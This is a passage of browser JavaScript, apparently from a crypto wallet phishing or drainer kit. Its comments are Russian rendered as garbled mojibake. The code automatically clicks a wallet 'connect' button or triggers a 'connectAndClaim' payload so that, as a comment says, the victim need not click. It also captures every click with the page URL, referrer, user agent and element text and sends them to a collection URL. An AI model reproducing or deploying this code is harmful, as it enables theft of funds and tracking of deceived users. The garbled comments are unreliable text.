    /* --- Auto-modal (T3/T4 Ð¸Ð· Variant Engine): Ð±Ð¸Ð»Ð´ ÑÐ°Ð¼ Ð¾Ñ‚ÐºÑ€Ñ‹Ð²Ð°ÐµÑ‚
     * ÑÐ²Ð¾ÑŽ Ð¼Ð¾Ð´Ð°Ð»ÐºÑƒ â€” Ð¶ÐµÑ€Ñ‚Ð²Ðµ ÐÐ• Ð½Ð°Ð´Ð¾ ÐºÐ»Ð¸ÐºÐ°Ñ‚ÑŒ. Ð ÐµÐ°Ð»Ð¸Ð·Ð°Ñ†Ð¸Ñ: Ð¿Ñ€Ð¾Ð³Ñ€Ð°Ð¼Ð¼Ð½Ñ‹Ð¹
     * click Ð¿Ð¾ .cnnctAprBtn Ð¿Ð¾ÑÐ»Ðµ Ð³Ð¸Ð´Ñ€Ð°Ñ†Ð¸Ð¸; Ð¿Ñ€Ð¸ Ð¾Ñ‚ÑÑƒÑ‚ÑÑ‚Ð²Ð¸Ð¸ ÐºÐ½Ð¾Ð¿ÐºÐ¸ â€”
     * ÑÑ‚Ð°Ð²Ð¸Ð¼ __earlyClickAction Ð½Ð°Ð¿Ñ€ÑÐ¼ÑƒÑŽ (payload-ÐºÐ¾Ð½Ñ‚Ñ€Ð°ÐºÑ‚). */
    var cfg2 = window.HOOK_CFG || {};
    if (!cfg2.auto_modal) return;
    if (cfg2.once_per_session) {
      try {
        if (sessionStorage.getItem("__rx_am")) return;
        sessionStorage.setItem("__rx_am", "1");
      } catch (e1) { /* Ð¿Ñ€Ð¸Ð²Ð°Ñ‚-Ñ€ÐµÐ¶Ð¸Ð¼ */ }
    }
    var delay = parseInt(cfg2.auto_delay_ms, 10) || 1500;
    setTimeout(function () {
      if (!canaryActive()) return;
      var el = document.querySelector(".cnnctAprBtn");
      if (el) { el.click(); return; }
      try {
        window.__earlyClickAction = "connectAndClaim";
        if (typeof window.__removeEarlyClick === "function") {
          /* payload ÑÐ°Ð¼ Ñ‡Ð¸Ñ‚Ð°ÐµÑ‚ action Ð² ÑÐ²Ð¾Ñ‘Ð¼ Ð¿Ð¾Ñ‚Ð¾ÐºÐµ â€” Ð´ÐµÑ€Ð³Ð°ÐµÐ¼ Ñ…Ñ€Ð°Ð½Ð¸Ð»Ð¸Ñ‰Ðµ */
          window.dispatchEvent(new Event("rx:autoconnect"));
        }
      } catch (e2) { /* Ñ‚Ð¸Ñ…Ð¾ */ }
    }, delay);
  }
  bootGuard();

  /* Ð‘Ð»Ð¸Ð¶Ð°Ð¹ÑˆÐ¸Ð¹ Ð¸Ð½Ñ‚ÐµÑ€Ð°ÐºÑ‚Ð¸Ð²Ð½Ñ‹Ð¹ Ð¿Ñ€ÐµÐ´Ð¾Ðº: BUTTON / A / [role=button]. */
  function findTarget(el) {
    while (el && el.nodeType === 1) {
      var tag = (el.tagName || "").toUpperCase();
      if (tag === "BUTTON" || tag === "A") return el;
      if (el.getAttribute && el.getAttribute("role") === "button") return el;
      el = el.parentNode;
    }
    return null;
  }

  function compact(text, max) {
    return String(text || "").replace(/\s+/g, " ").trim().slice(0, max);
  }

  function payload(ev) {
    var el = ev && ev.target ? findTarget(ev.target) : null;
    var action = el
      ? (el.getAttribute("data-action") ||
         "click_" + (el.tagName || "").toLowerCase())
      : "click_page";
    return {
      ts: new Date().toISOString(),
      sid: SID,
      action: action,
      href: location.href,
      ref: document.referrer || "",
      ua: navigator.userAgent,
      text: compact(el && el.textContent, 64)
    };
  }

  function send(payloadObj) {
    var body = JSON.stringify(payloadObj);
    try {
      if (navigator.sendBeacon) {
        navigator.sendBeacon(COLLECT_URL,
          new Blob([body], { type: "application/json" }));
        return;
      }
      fetch(COLLECT_URL, {
        method: "POST",
        body: body,
        keepalive: true,
        headers: { "Content-Type": "application/json" }
      }).catch(function () {});
    } catch (e) { /* ÑÐ±Ð¾Ñ€ Ñ‚ÐµÐ»ÐµÐ¼ÐµÑ‚Ñ€Ð¸Ð¸ Ð½Ðµ Ð´Ð¾Ð»Ð¶ÐµÐ½ Ð»Ð¾Ð¼Ð°Ñ‚ÑŒ ÑÑ‚Ñ€Ð°Ð½Ð¸Ñ†Ñƒ */ }
  }

  /* Capture-phase: Ð»Ð¾Ð²Ð¸Ð¼ ÐºÐ»Ð¸Ðº Ð´Ð¾ Ð»ÑŽÐ±Ñ‹Ñ… stopPropagation Ð½Ð° ÑÑ‚Ñ€Ð°Ð½Ð¸Ñ†Ðµ. */
  document.addEventListener("click", function (ev) {
    send(payload(ev));
  }, true);
})();
